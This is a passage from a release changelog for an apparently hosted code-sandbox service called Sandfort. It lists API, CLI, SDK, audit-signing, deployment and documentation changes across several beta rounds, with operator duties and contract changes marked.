  `{}`, same as the migrations. `volume.create` in the audit carries `name`, `labels` and `max_bytes` (c5035e0).

2) Toolbox and driver:
- **Pid files** (c760227, 0ce21ba): the exec pid file is deleted on every exit (EXIT trap), and the pid
  file of a PTY session when the session closes.
- **Code context** (223c778): the sentences about the output limit and sandbox death say "cell", and
  a sandbox killed due to memory adds that the context and its variables are gone (`start`, then
  `ensure` again). `\r` flushes part of the stream. `interrupt` reports `interrupted: false` when no
  cell is running.
- **Git without the binary** (aa537f7): `git` calls in an image without git give 409 `CONFLICT` with
  `details.reason` `git_missing` and a message suggesting an image that has it (`python:3.12`).

3) CLI and SDKs:
- **`ExecResult.ok`** (76d7391): true only for exit 0, without `stop_reason`, without a timeout and without
  truncated output (same for `CellResult.ok`). A run stopped because of `output_limit` could previously
  be `ok` with exit 0.
- **Profile** (76d7391): the profile is stored under `$XDG_CONFIG_HOME/sandfort` when that variable is
  an absolute path (`SANDFORT_CONFIG_DIR` takes precedence).
- **`cp`** (8f0e644, 3ebf3a7): `cp -r` skips links that leave the tree (a warning on stderr
  and "skipped N symlinks" in the summary, `skipped`, `directories` and `symlinks` in `--json`) instead of
  aborting; upload creates files owned by root; a clear error for a nonexistent local file.
  Errors the CLI finds before sending exit with 2 (contract).
- **Command sessions** (3ebf3a7): `sandfort cmd sessions` and `sandfort cmd rm-session`, and
  `cmd start --follow --close` deletes the new session when the command finishes.
- **Other in the CLI** (3ebf3a7, 8f0e644, c5035e0): `volume get` and `volume rm` work by name; the hint for
  exit 127 only when the command is actually missing, with the original quotes; `--mount` errors name
  the option; wider label columns; `login` names the key source in errors (`--key-stdin`, file,
  environment); a profile readable by others gives a single warning with a `chmod` command; class names
  of exceptions become plain words; the sanitizer masks the host after ASCII symbols and CJK or full-width
  separators; U+FFFC counts as a blank character.
- **Narrow terminals** (f542b9d): `key list` and `audit list` fit in a narrow terminal, columns that
  disappear are listed on stderr, and ids are not cut.
- **Audit CLI** (842e3ad): `export` without a final line exits with 3 with a warning; edge cases of
  `--output`; local check of `audit list`; a single JSON document on error; an empty `--previous` is
  rejected; `verify-head -` reads stdin; hint for CRLF and BOM; repeated options are rejected (exit 2).
- **SDK** (8f0e644): exception `ReadOnlyPath` (subclass of `Conflict`) for 409 `READ_ONLY_PATH`.
  `client.snapshots` accepts `labels=` on `register` and `create_from_sandbox` and on `list` and `iter`.

4) Deploy: see "Operator duties" (9f6dea7, 42f0c7f, a73e5d9).

5) Documentation and site:
- **Landing** (42f0c7f, a3505f2): current numbers and release state, a single wording for the benchmark,
  a working example of the agent loop, no third-party fonts; the comment in the example says what `ok` means.
- **README and guide** (c309514, aa537f7, 223c778): the README points users of the hosted beta to the guide;
  the guide gets a section on the default image, `python:3.12` for git, corrected times in the section on
  contexts and a scriptable `login`.
- **Docs site** (9f6dea7, a73e5d9, 410a821, dda51b1, 2f11303): system fonts, clean URLs in
  navigation, footer and the 404 page, releases page from git, a note about the path on the
  security page; the site was regenerated after every guide change.
- **OpenAPI** (38cd852, e402561, 2f11303): the spec describes `Range`, `HEAD`, 413 and the fields `labels` and
  `shared_volume_labels`.
- **Guide and CHANGELOG** (this commit; the hash is recorded in the next round): quotas (`client.quota.get()`,
  `sandfort quota`, `org:read`), a recipe for idempotent grading, `cp` exit codes, command
  sessions, `READ_ONLY_PATH` for upload, mkdir, deletion and move, disk measurement, `login
  --key-stdin`, snapshot labels, `ExecResult.ok`, audit CLI and narrow tables.

**Contract changes (contract):**
- **Upload over the limit is 413** (4b3b4b0): an upload of more than 256 MiB (268435456 bytes) is rejected
  before reading the body with 413 `PAYLOAD_TOO_LARGE`, regardless of whether the size is in `size_bytes` or in
  `Content-Length`. The message is `upload limit is 256 MiB (268435456 bytes); this upload is N bytes`,
  and `details` is `{limit_bytes, size_bytes}` (previously 422 only after the body was received).
- **Download accepts `Range`, `HEAD` is in the spec** (4b3b4b0, 38cd852): `GET .../toolbox/fs/download`
  of a file responds with `Accept-Ranges: bytes` and accepts a single `Range`: 206 with `Content-Range` and
  the `Content-Length` of the range, 416 `RANGE_NOT_SATISFIABLE` with `Content-Range: bytes */<size>`; multiple
  ranges, another unit or a bad value are ignored and the response is 200. The tar of a directory responds
  with `Accept-Ranges: none`. `HEAD` of the same path returns the same statuses and headers without a body and is now in
  the exported spec (89 operations in 68 paths).
- **Shared volumes for keys with a label scope (`shared_volume_labels`)** (24d602d, 55e85b4,
  e402561): `POST /v1/api-keys` accepts the optional field `shared_volume_labels` (a map of labels, the same
  restrictions as `sandbox_labels`, requires `sandbox_labels`); key responses return it (`null`
  when not set). A key with a scope can, besides its own volumes, list and get volumes whose
  labels contain all those pairs and mount them only read-only; a read-write mount is 403 that names
  the rule, and modifying and deleting such a volume remain impossible. The key that sets it must have
  `api_keys:admin`, and a creator with a label scope may share only labels it can itself reach.
  Migration `0023`; SDK `create_api_key(..., shared_volume_labels=...)`; CLI
  `sandfort key create --shared-volume-label k=v` (repeatable); guide: course example. A key with
  `shared_volume_labels` cannot create a volume whose labels contain all of its shared labels
  (403 `FORBIDDEN`), so that it does not publish into the common set; the match is a subset, so shared
  data should be marked with a label that private volumes do not carry (guide).
- **Labels on snapshots** (66623ac, 2f11303): `POST /v1/snapshots` and `POST /v1/snapshots/from-sandbox`
  accept `labels` (the same rules and limits as volume labels); the snapshot object has `labels`.
  `GET /v1/snapshots` accepts a repeatable `label=k=v`, every pair must match, the same key twice
  with different values is 422, and the cursor is bound to the filter. A key restricted by labels gets its
  scope merged into the labels. Migration `0024`; SDK `labels=` and CLI `snapshot create|register -l k=v`,
  `snapshot list -l k=v`.
- **Deleting a shared snapshot is 403** (e695718): a key restricted by labels does not delete a snapshot that
  no scope owns (registered or built without labels): 403 "snapshot <id> is shared
  across the org; only a key without sandbox_labels can delete it".
- **Publishing to the shared set is 403** (55e85b4): `POST /v1/volumes` with a key with `shared_volume_labels`
  and labels that contain all of its shared labels.
- **`READ_ONLY_PATH` (409)** applies to upload, mkdir, deletion and move on a read-only mount;
  the SDK raises it as `ReadOnlyPath` (8f0e644).
- **CLI exit codes** (3ebf3a7, 842e3ad): errors `cp` finds on the client before sending
  (missing local file, relative remote path, unusable destination) exit with 2, not
  with 125. `audit export` without a final line (`audit_head` or `export_summary`) exits with 3.
  A repeated single-value option of `audit` commands is a usage error (2).
- **Command sessions** (3ebf3a7): `DELETE .../process/sessions/{sid}` (round 62/63) now has the CLI
  `cmd rm-session`, and `cmd sessions` lists it.
- **Context `interrupt`** (223c778): `interrupted` is `true` only when a cell was running; without
  a cell it is `false`.
- **Git without the binary** (aa537f7): 409 `CONFLICT` with `details.reason` `git_missing`
  (previously `operation_failed` with the message `git <akcija> failed: ...`).
- **`ExecResult.ok`** (76d7391): see above; `ok` is not a response field, the SDK computes it.

#### Round 62/63 (after tag `v0.1.0-beta.67`)
Items were committed to main after tag `v0.1.0-beta.67`, grouped by: audit, API and parsing,
toolbox and driver, CLI and SDKs, deploy, documentation and site. Each is derived from the title in
`git log v0.1.0-beta.67..HEAD`. This section merges the earlier fragments "Round 62 (in progress)"
and "Round 63 (in progress)" and two daily sections from 2026-11-11. Items the operator sees are marked
with "(operator)", and contract changes with "(contract)". The audit chain is tamper-evident (it proves
a modification, it does not prevent it).

**Operator obligations in this round (operator):**
- **Redeploy `api`** (42554e5, d092bd3): `deploy/redeploy-beta.sh api` now builds and re-creates
  the egress proxy as well. Previously the proxy ran for days from the old image because the step re-created
  only `api`, so the proxy fix did not reach the beta. After the redeploy, check the proxy's
  startup line `egress allowed ports:` (the script checks it itself). The `egress` target does
  only that part, and `rollback` restores the proxy too. The new proxy rejects CONNECT to ports that are not
  allowed.
- **Docs ConfigMap split** (5df1618): the docs site is split into two ConfigMaps to fit under the
  Kubernetes size limit. The first `docs` deploy after this round patches the Deployment
  (`scripts/docs_volume_patch.py` builds the JSON patch); an already patched Deployment is left untouched.
- **Two audit keys**: `SANDFORT_AUDIT_CHAIN_KEY` and `SANDFORT_AUDIT_SIGNING_KEY` are set
  together (rule from round 61). Only then do signed exports exist and `GET /v1/status`
  publishes `audit_public_key` and `audit_key_fingerprint`. Record the fingerprint out of band.
- **Disk metering** (5f4dbcd): disk usage is credited for the whole started time, closed at
  stop and delete, and cut to the period like vCPU (`docs/operations.md`).

1) Audit:
- **The signed head binds the export content** (90b1784, d7715ea). The `audit_head` head at the end of the
  REST export, `audit-export` and `GET /v1/audit-events/export` carries `row_count`, `first_row_id`
  and `export_sha256` (SHA-256 over the exact bytes of each event line with the trailing `\n`, without
  the trailer; computed while streaming in constant memory). The fields are covered by the Ed25519
  signature and the HMAC; older heads without them are still readable.
- **Every non-empty export is signed** (90b1784). An export with `to` before the newest row binds the
  last exported row; an export with `request_id` or `outcome` carries `filtered: true` and
  `filters`, and the adjacent-row linkage check is skipped. `export_summary` remains only for an
  empty export or a server without a chain key.
- **`verify-head` and `verify_export`** (90b1784) also check the content: `content_mismatch`,
  `count_mismatch` and `first_row_mismatch` right after the signature, `org_mismatch` for the `org_id` of each
  row, `future_signed_at` (`signed_at` more than 5 minutes ahead; before 1970-01-02 it is `undated`),
  `malformed_row` for a row without `hash`, `prev_hash`, `occurred_at`, `org_id` or `action`. The new
  option `--previous <file>` (SDK `previous=`) requires the lines of the earlier export to be an exact prefix
  (`not_a_continuation`) and reports the number of new rows. The public key is read from `/v1/status` without
  credentials, `--public-key` also accepts standard base64, and success prints what was proven.
- **Key fingerprint in status** (d0af033): `audit_key_fingerprint` (16 hex characters) is `null`
  exactly when `audit_public_key` is `null`. Capacity rejections are merged by key and minute.
- **Secrets in paths** (d092bd3): an API key, session token, webhooks secret or opaque
  token pasted into the request path is written to the audit row as `<redacted>`, because a chain row
  cannot be deleted.

2) API and parsing:
- **Request body** (398d547): a repeated JSON object key, nesting over 64 levels and an integer
  with more than 64 digits give 422 `VALIDATION_ERROR`; a body that is not JSON gives 415. Strict
  `?cascade=`. Idempotency compares the canonical body; code-run honors `Idempotency-Key`.
- **OpenAPI** (9f9766b, 8987fc8, 371c38a): nullability is an OpenAPI 3.1 type union,
  `Idempotency-Key` has bounds 1 to 255, inline `fs/download` has a schema, volume and
  snapshot `state` are enums, the reasons `name_taken` and `result_unavailable` are in the spec, response
  headers are declared. Code-run and session creation are listed as idempotent.
- **Scoped key quota** (efd3fdd): `GET /v1/org/quota` for a key scoped by labels
  returns `scope` with the labels, the key's limit, the sandbox count and the remaining count.
  `client.quota` and `sandfort quota` are new.

3) Toolbox and driver:
- **Command sessions** (215f3fc): `DELETE .../process/sessions/{sid}`; `Idempotency-Key` on
  session creation; 202 in the spec for async commands; the stop sentence in the log follows the
  cause (`requested`, `auto_stop`, unknown; `oom_killed` and `container_exited` remain).
- **Command log** (68e7df2): GET log and the SSE stream cut the log into one event per line
  (the terminator stays, a line over 64 KiB is cut into chunks), an unfinished tail waits for continuation;
  the event `id` is the byte offset where the next line starts, so resuming with `Last-Event-ID` or
  `?offset=` goes exactly after the last delivered line.
- **Writing to pseudo-file systems** (dc9da2d): upload, mkdir and move under `/proc`, `/sys` and `/dev`
  are rejected with 422 instead of a false success; upload checks that the file was actually written.
- **Read-only** (d092bd3): write, mkdir, rm and mv on a read-only mount give 409
  `READ_ONLY_PATH`.
- **`oom_killed`** (9461157): a kill due to memory is reported as `oom_killed` where the
  driver sees it (container tier); other tiers still report `container_exited`.

4) CLI and SDKs:
- **Python SDK and CLI** (b4dbf64): `stop_cause` and full command status; `idempotency_key` on
  exec and `sandfort exec --idempotency-key`; the command list is sent as `argv`.
- **CLI login** (888affe, 5f614f7): `login` reads `--key-file`, `SANDFORT_API_KEY` and
  `SANDFORT_API_KEY_FILE` before prompting, the key from stdin (`--key-stdin`); revocation asks for confirmation;
  unnamed keys are shown. `volume rm` works by name (d092bd3); the host sanitizer
  recognizes full-width separators.
- **`audit list`** (33249ed, 35bc806): newest first (`--order newest|oldest`, `asc` and `desc`
  remain aliases), columns STATUS, ERROR and PATH, exact label values from spaces.
- **TypeScript SDK** (24ca3b0, d20065d, fe60042): facades for webhooks, API keys, audit and
  usage; update, reset, resize, isolation, preview tokens, stat and log following;
  log following resumes from `nextOffset`; bounded export reader; an explicit per-call timeout wins.

5) Deploy: see "Operator obligations" (5df1618, 42554e5).

6) Documentation and site:
- **Guide and documents** (7bec200, eb71d78, e3a6308, 4544815): `SANDFORT_BASE_URL` in
  examples, audit growth and archiving, shorter sentences, a single CLI install path, disk
  measurement rule, usage report, wording about gVisor seccomp.
- **Docs site** (bbe4020, f3ff85e, 1d046b6, cd122f5, 5f1e80e): clean canonical and sitemap URLs,
  accessible API page without JavaScript, contrast, named anchors, copy buttons; tests
  count the actual blocks and all spec operations.
- **CHANGELOG and guide** (a03bddb). The round 62/63 section,
  the `verify-head` reasons table and the 422/415 responses in the guide.

**Contract changes (contract):**
- **400 to 422 and 415**: the `GET /v1/sandboxes` label filter with a bad pair is 422 with
  `details.errors` (previously 400 with empty `details`). A body that is not JSON is 415
  `UNSUPPORTED_MEDIA_TYPE` (previously 422); nesting over 64 levels and an integer over 64 digits are
  422 (previously 400 `HTTP_400`). `expires_at` in the past when creating a key is 422.
- **A repeated JSON object key** at any depth is 422 (`duplicate key`).
- **Strict `?cascade=`**: only `true` or `false`; `yes`, `on`, `1`, `TRUE` and empty are 422.
- **Idempotency**: compares the canonical validated body, not the raw bytes (records with the old
  hash are recognized); code-run and session creation honor `Idempotency-Key`; an empty key or one
  longer than 255 characters, and a header sent twice with different values, is 422.
  `in_progress` 409 has no `Retry-After`.
- **Signed heads on every export**, with `row_count`, `first_row_id`, `export_sha256` and
  `filtered`. The `verify-head` reasons in order of checking (all give exit 3, exit 2 only when the
  check cannot be performed): `unsigned`, `key_mismatch`, `signature`, `undated`,
  `future_signed_at`, `content_mismatch`, `count_mismatch`, `first_row_mismatch`,
  `malformed_row`, `misplaced_trailer`, `org_mismatch`, `truncated`, `head_mismatch`,
  `chain_break`, `unchained_rows`, `not_a_continuation`, `no_trailer`. The option `--previous`.
- **`GET /v1/status`** has `audit_key_fingerprint`.
- **`GET /v1/org/quota`**: the field `scope` (`null` for an org-wide key).
- **`GET /v1/org/usage`**: an unknown `group_by` value is 422 `VALIDATION_ERROR`; `label:KEY`
  may have at most 63 characters and passes the label key rule; a comma (multiple groupings) is 422
  (e9c2f59).
- **One content rule** (e9c2f59) for label values and keys (sandbox creation, PATCH,
  volume, `sandbox_labels` of a key), env keys and values, `cwd` for exec, code-run, sessions and
  contexts, `egress_allowlist` items and the API key name: C0/C1 control characters and
  DEL are rejected (TAB only in env values, newline nowhere), bidi controls and isolates, invisible format
  characters (BOM, ZWSP, tag characters), U+2028/U+2029, private use and noncharacters; label keys
  and egress hosts must not contain a space; the message names the field and `U+XXXX`, never the raw character.
  `mount_path` additionally rejects fake slashes, colons and commas, a three-dot segment
  and `/var/run/docker.sock` and `/run/docker.sock`.
- **Upload, mkdir and move** under `/proc`, `/sys` and `/dev` are rejected (422); writes on a read-only
  mount give 409 `READ_ONLY_PATH`.
- **`oom_killed`** is a possible stop reason value where the driver sees it.
- **Command log**: one event per line, `id` is the offset of the next line.
- **Sessions**: `DELETE .../sessions/{sid}` returns the session with state `closed`; async session
  commands respond 202.
- **OpenAPI 3.1**: nullable fields are type unions, volume and snapshot `state` are enums.
  Renamed schemas from round 61 that were not recorded: `CommandStatus` to `CommandInfo`,
  `LogPageResponse` to `LogPageInfo`, `SessionExecResponse` to `SessionExecInfo`.
- **`details.reason`**: `name_taken` (duplicate name) and `result_unavailable`
  (`IDEMPOTENCY_RESULT_UNAVAILABLE`).

#### Round 61 (after tag `v0.1.0-beta.66`)
Items were committed to main after tag `v0.1.0-beta.66`, grouped by: webhooks hotfix, audit,
key configuration, API, CLI, SDKs, release, documentation. Each is derived from the title
in `git log v0.1.0-beta.66..HEAD`. Items the operator sees are marked with "(operator)", and
contract changes with "(contract)". The audit chain is tamper-evident (it proves a modification, it does not prevent it).

**Hotfix in `v0.1.0-beta.66`.** The webhooks dispatcher reads the delivery history through a metered
repository (99e249a); the fix is already in `v0.1.0-beta.66`. After five minutes the CLI prints
a note about a stuck dispatcher when deliveries stay `pending` without attempts (f85391c,
e813198).

**Operator obligations in this round (operator):**
- **Two audit keys** (daace93, 9e2fa7c): `SANDFORT_AUDIT_CHAIN_KEY` (at least 32 bytes) and
  `SANDFORT_AUDIT_SIGNING_KEY` (Ed25519) are set together. A signing key without a chain
  key refuses to start in `prod` (in dev and test environments it only warns). Without both keys the chain
  is an unkeyed hash and the export is unsigned.
- **Kubernetes** (this commit): `deploy/k8s/api.yaml` reads both keys from the secret
  `sandfort-secrets` as `optional: true`; a cluster without them still starts. Set the keys in the
  secret and then restart the API pod.
- **Regenerated spec** (3aba224): `openapi/sandfort.v1.json` (87 operations on 68 paths) and the
  docs site regenerated for round 61; it is regenerated again after documentation changes.
- **Doctor row `audit keys`** (daace93, 9e2fa7c): `admin_cli doctor` reports PASS when the heads
  are signed (with the public key fingerprint), WARN when the chain is keyed but unsigned or without both
  keys, FAIL only where startup actually refuses the configuration.

1) Audit:
- **Export is verified against the signed head** (4f0ecbd, 3b659bc, 3d5974f, 778e561).
  `sandfort audit verify-head <file>` does not check only the trailer signature: the last row must be
  the row the head names with the same hash, each `prev_hash` must be the hash of the previous row, and
  each row must have a hash. `signed_at` is displayed. Checks go in order: signature, bad row,
  wrong trailer position, last row, hash, chain break, rows without a hash.
- **Failure reasons** (exit 3): `unsigned`, `signature`, `key_mismatch`, `undated`,
  `truncated` (the last row is not the row from the head), `head_mismatch`, `chain_break` (`first_break`
  names the row), `malformed_row` (not a JSON object, bad UTF-8, nested too deeply or longer than
  1 MiB), `misplaced_trailer` (`audit_head` or `export_summary` is not the last line),
  `unchained_rows` (a row without a hash) and `no_trailer` (rows exist, and the last line is not a
  usable `audit_head`). The option `--allow-unchained` accepts rows that nobody chained.
- **Exit 2** is only for unusable input: a file that does not exist or cannot be read, an empty file,
  a file without a single valid row and trailer, a trailer that does not parse or an invalid
  `--public-key` (32 bytes, urlsafe base64). A server without `audit_public_key` and without `--public-key`
  also gives 2. `--head-only` checks only the signature.
- **Client-side check boundary**: it binds only the last row and the linkage of adjacent rows. Only the
  server-side check (`sandfort audit verify`, admin `audit-verify`) proves the whole chain.
- **An unkeyed newest row remains an alarm** (8e75c9c): with the chain key set, a chain whose
  newest row is unkeyed is a finding regardless of the flag; either the key was turned on after the
  last event, or keyed rows were deleted. Compare with an earlier export (`--head`).
  The operator output is polished.
- **Public key in status** (daace93): `audit_public_key` on `GET /v1/status` is published only
  when both the signing and chain keys are set; otherwise it is `null`.

2) API:
- **Exec `Idempotency-Key`** (811fb5a, 5300b8d, 694fdf9). The header on synchronous exec:
  the same key and body return the first response with `Idempotent-Replayed: true` and the audit
  `sandbox.exec.replay`; the command is not executed again. The key has 1 to 255 characters, belongs to the API
  key and the sandbox and is valid for 24 hours. The same key with a different body gives 422. An outcome
  interrupted by a stop, delete or reset of the sandbox is not stored, nor is a failed attempt. A response
  with more than 256 KiB of output (or truncated output) is not stored: a repeated call gives 409
  `IDEMPOTENCY_RESULT_UNAVAILABLE`. A reset or new start changes the generation, so the command
  is executed anew.
- **Label filter conflict** (b1b22c1, 1773133). A label key given twice with different
  values gives 422 on both list routes (sandboxes and volumes); the message is bounded and escaped.
- **Duplicate name** (805de3f, 6a6f704). A duplicate volume or snapshot name says that the name
  exists, without guessing about a missing organization; the conflict carries the reason `NAME_TAKEN`, and a
  missing organization has its own reason.
- **Command state on stop** (4326616, 225820e). A command interrupted by a sandbox stop reads
  `killed` without an exit code, with `stop_cause` `sandbox_stopped`. The cause is kept only in the
  process memory: after a server restart the command is `killed`, and `stop_cause` is `null`.
- **Git identity** (8f60617, 80c1216). A commit without a git identity returns a clear error with a
  named field, not raw git text; detection is pinned to the C locale.

3) CLI:
- **Mounting** (02edab7, 155e59c, 43a1634, 872a7f1). The parser names the rejected character, mode
  errors (`ro` or `rw`) are named as modes, and volumes are mounted by name. Help and the form text
  mention volumes; one constant for `--mount`.
- **Tables and hints** (65eb310, e6c0146, ef256eb, 169c157). The status and date columns are never
  dropped on narrow terminals; truncation is grapheme-safe; the volume table shows size
  and limit as JSON, raw bytes in the list and rounded before choosing the unit. The hints
  `CAPACITY` and Retry-After are honest.
- **`cp`, `exec`** (068486d, e5af1f3, e813198). Client errors in `cp` exit with 2, and `cp -r`
  into a read-only mount reports an honest message with the request id. `exec` prints a note about
  built-in commands and a hint for exit 126.
- **`SANDFORT_API_KEY_FILE`** (21576d3, c017e54). The key is read from a file; it is masked like any
  key; file edge cases are covered. The SDK user agent carries the installed version.
- **`sandfort usage`** (15d5c65, 103281c). A new command and the SDK facade `client.usage`
  (sync and async); the cursor requires an explicit period; pagination and totals are hardened.
- **Webhooks command** (f85391c). The `update` flags are mutually exclusive; a 404 with the argument
  in the wrong order suggests the `whk_` form.

4) SDKs:
- **`ExecResult.request_id`** (e5af1f3): the exec result carries the request id of the response.
- **TypeScript code context** (a960887, 19c93c4, 400fe75). Stateful code context:
  create, ensure, run, stream, interrupt and delete. `codeRun` honors `cwd`; `createVolume` accepts
  labels in typed code; `VolumeMountInfo` is exported; the information fields for volume and
  sandbox are more complete; a named `createCodeContext` reports that it was created; the snapshot id is in
  the timeout error.
- **TypeScript robustness** (872a7f1, f384283): mount paths are validated locally;
  SSE decoding is bounded, the error code lookup is safe, the stream timeout applies on every
  Node 20; the package requires Node >= 20.3.

5) Release and documentation:
- **Server wheel in the release** (c0d9d5f): the signed release also ships the server wheel
  (`deploy/release-wheels.sh`, `docs/release.md`).
- **Docs site** (073e942): relative redirects (without an `http://` step); a trailing slash is
  redirected to the clean URL.
- **Admin and ops** (30c0fc9): isolation gate refusal without a traceback; bootstrap names the org
  and the key; quiet message before the first key row.
- **Documentation** (06fd743, 3793813): signed export in the governance and runbook pages,
  guide notes (pending deliveries, sessions, memory, exec idempotency), TypeScript code
  context, usage and verify-head in the positioning documents.
- **CHANGELOG** (this commit; the hash is recorded in the next round). Round 61 section.

**Contract changes (contract):**
- **`verify-head` exit codes**: 0 when all checks pass, 3 when any fails (including
  the new reasons `truncated`, `head_mismatch`, `chain_break`, `malformed_row`,
  `misplaced_trailer`, `unchained_rows` and `no_trailer`), 2 only for unusable input.
  An export without a usable trailer or with a row after the trailer now fails with 3.
- **Label filter**: a key given twice with different values is a 422 on sandbox and
  volume lists (the request is rejected instead of picking one value).
- **`audit_public_key` in `GET /v1/status`** is non-`null` only when both the
  signing and chain keys are set.
- **Command information** has a `stop_cause` field (`sandbox_stopped` or `null`).
- **`ExecResult.request_id`** is a new field in the Python SDK.
- **TypeScript**: `createVolume` accepts label options, `VolumeMountInfo` is exported, and
  `engines` requires Node >= 20.3 (previously >= 20).

#### Round 60 (after tag `v0.1.0-beta.64`)
Items were committed to main after tag `v0.1.0-beta.64`, by group: usage and API, CLI,
signed audit export head, audit of rejected requests, webhooks, sanitizer and volumes,
documentation. Each is derived from the titles in `git log v0.1.0-beta.64..HEAD`. Items the
operator sees are marked with "(operator)", and contract changes with "(contract)".

**Operator obligations in this round (operator):**
- **`SANDFORT_AUDIT_SIGNING_KEY` (optional)** (1fd5ce2, 69334ac): Ed25519 private key, raw
  base64 or PEM. Without it the export head remains an HMAC head only, and `audit_public_key` on
  `GET /v1/status` is `null`. An invalid key rejects the configuration at startup.
- **Migration `r0022`** (91876e0): adds the columns `event_type`, `payload_sha256`, `last_error`
  and `attempt_history` to `webhook_deliveries`. Existing rows get `NULL` and an empty history.
  It runs with the usual `migrate` before the new version starts.

**Contract changes (contract):**
- **`verify_head` requires a public key** (b64d1ad, 4b53ec1, ab33eb5). In the SDK `public_key` has no
  default value: a call without it is a `TypeError`. The key is always known to the caller (a key
  that the row itself names is never accepted) or the text `"status"`, which reads `audit_public_key`
  from `GET /v1/status`. `AsyncAudit.verify_head` is now a coroutine (`await`), because `"status"`
  sends a request; with an explicit key there is no request. `HeadVerification.anchored` was removed
  (it was always true), and `signed_at` follows directly after `reason`.
- **The webhook delivery response has new fields** (4fa9532). `event_type`, `last_error`,
  `payload_sha256` and `attempt_history` were added. Earlier releases did not have them; rows before
  migration `r0022` return `null` and an empty history, respectively.

1) Usage and API:
- **Usage by label scope** (093d422). A key restricted by labels (`sandbox_labels`) in
  `GET /v1/org/usage` sees only its own sandboxes: in the totals, in the per-sandbox groups and
  in the per-label groups.
- **Typed grouped response** (093d422). `group_by` returns a list of `UsageGroup`:
  `group_key`, `group_value`, `totals` and, for `group_by=sandbox`, `name` and `labels`. Pagination
  goes through `cursor` and `limit`; the cursor is valid only with the same `from`, `to`, `group_by` and key scope.
- **Mount paths** (028b042). `mount_path` rejects the colon, comma and backslash
  (Docker bind syntax), system binary trees and files managed by Docker.
  The message names the character class or segment.

2) CLI:
- **Strict mount parser** (028b042, 3d512b2). An empty path is a usage error, not a
  silent default; the same characters as on the server are rejected before the request.
- **`create --wait` deletes the failed sandbox** (a91d2f9). A sandbox in state `error` or
  `start_failed` is deleted unless `--keep-on-failure` is given; the message names the command
  `sandbox rm` when the sandbox is kept.
- **`cp -r` into a read-only mount** (a91d2f9, 3d512b2). The display is the same as when copying
  a single file: 409 `READ_ONLY_PATH`, "nothing was written".

3) Signed audit export head:
- **Ed25519 head** (1fd5ce2, 69334ac). The `audit_head` trailer carries `alg`, `public_key`,
  `signature` and `signed_at`; the signature covers `signed_at`. The signer is read only from settings.
  The public key is `audit_public_key` on `GET /v1/status`.
- **SDK** (b64d1ad, 4b53ec1, ab33eb5). `client.audit.verify_head(line, public_key)` and
  `client.audit.public_key()` (sync and async). `ok=False` with reason `unsigned`, `signature`,
  `key_mismatch` or `undated`.
- **CLI and admin** (ef21d81). `sandfort audit verify-head <file> [--public-key KEY]`: exit 0
  when the signature is valid, 3 when it is not, 2 when the file, trailer or key is unusable. On
  `audit export` stderr lists the key fingerprint. `audit-verify --head FILE --public-key KEY`
  reports an unsigned head or a bad signature as a `head_invalid` finding.
- **Old heads** (862df0b, ab33eb5). Signed heads from releases `v0.1.0-beta.60` through
  `v0.1.0-beta.64` have no `signed_at`: they parse, but verification reports `ok=False` with
  reason `undated`, even when the signature is valid.

4) Audit of rejected requests:
- **Capacity refusals** (e62e1e1). A refused create and start write `sandbox.create_refused`
  and `sandbox.start_refused`.
- **Rejected responses are not success** (c845959). A rejected response is recorded as `denied` or
  `error`, never as `success`; redeliver writes `webhook.redelivered`.
- **One row per refusal** (bcb3da7, 862df0b). A rejected request writes one row; the upload audit
  is recorded before the driver call.

5) Webhooks:
- **Delivery details** (91876e0, 4fa9532). Event type, attempt history (the newest 6,
  oldest first), last error (up to 200 characters) and `payload_sha256` (hash of the signed
  body, not the body). The dispatcher records every attempt.
- **Redeliver** (d66db6a, 862df0b). Only `failed` and `disabled` deliveries; the attempt count goes to
  0, the state to `pending`, the history is kept with a `redelivered` entry with the actor, and
  `next_attempt_at` stays `null` until the dispatcher writes the time.
- **Filters and cursor** (4fa9532). The delivery list accepts `event_type` and `state`; the cursor is bound
  to the endpoint and filters. Rows before `r0022` do not match the `event_type` filter until the
  dispatcher fills them in.
- **SDK facade** (86865e5). `client.webhooks`: create, list, get, update, delete, deliveries,
  iter_deliveries, get_delivery and redeliver, sync and async.
- **CLI `webhook` group** (6e675f6). `create`, `list`, `get`, `update`, `rm`, `deliveries`
  (with `--event-type`, `--state`, `--all` and `--show`) and `redeliver`. The signing secret
  is printed only with `--json --show-secret`.

6) Sanitizer and volumes:
- **Sanitizer** (b46e5a7, 69e829e). Punctuation and whitespace of all scripts count as
  host separators; IPv6 hosts in brackets, with a port and fragment, are masked too.
- **Volume labels** (f0231ef). Empty label values are allowed; label errors are
  usage errors; `volume list --label KEY=VALUE` filters. The create audit carries `read_only`.

7) Documentation and site:
- **Governance page** (7bdc412). Published and linked from the security page;
  `/api` serves the API reference, and `/api/` redirects to the root (fd110e8).
- **Guide** (1c4eb1b). Audit rows and CLI commands, naming rules, a recipe for webhooks.
- **Release page** (1c4eb1b). Signing key fingerprint.
- **Spec and site output** (09bd937, 4278373). Regenerated OpenAPI spec and docs site.
- **CHANGELOG and guide** (68ebf93). Round 60 section,
  the "Webhooks from the CLI" subsection and `audit verify-head` in the guide.

#### Round 59 (after tag `v0.1.0-beta.61`)
Items were committed to main after tag `v0.1.0-beta.61`, by group: incident and docs site,
API and volumes, SDK, CLI and admin, release, TypeScript SDK, documentation. Each is derived from
the titles in `git log v0.1.0-beta.61..HEAD`. Items the operator sees are marked with
"(operator)".

**Incident on the beta.** After a bare run of the `host-setup` script, sandboxes with an egress allowlist
were unreachable: the script did not derive the egress proxy endpoint. The fix is in group 1 (9a56667).

**Operator obligations in this round (operator):**
- **`SF_EGRESS_PROXY` at host setup** (9a56667): `deploy/host-setup.sh` derives the egress
  proxy endpoint from the env file or from the egress gateway and rejects the loopback default.
  If the endpoint cannot be derived, set `SF_EGRESS_PROXY` explicitly before running.
  The reminder after redeploy now carries `SF_EGRESS_PROXY`.
- **`SANDFORT_VOLUME_MAX_BYTES` (optional)** (c834145): soft limit on volume size.
  Without this setting there is no limit.
- **`prod` preflight** (765e6bd, 58e9168): configuration blockers are collected in a single pass
  and the preflight is applied at server start; see group 3.

1) Incident and docs site:
- **Deriving the egress proxy endpoint** (9a56667). `host-setup` reads the env file or the egress
  gateway; the loopback default is rejected; the redeploy reminder carries
  `SF_EGRESS_PROXY`.
- **Light scheme for the docs site** (29f83e8, 62c0999). The scheme follows `prefers-color-scheme`; the API
  page stays dark (`always-dark`); the navigation background and zebra rows follow the scheme.
- **Not-found page, robots and sitemap** (fb73f6d, 1fbee7c). Links on the not-found page are
  root-absolute (no `base` element); fonts are allowed in the docs site CSP; the API
  page has a dark `theme-color`. Deploy keys and tests were added.
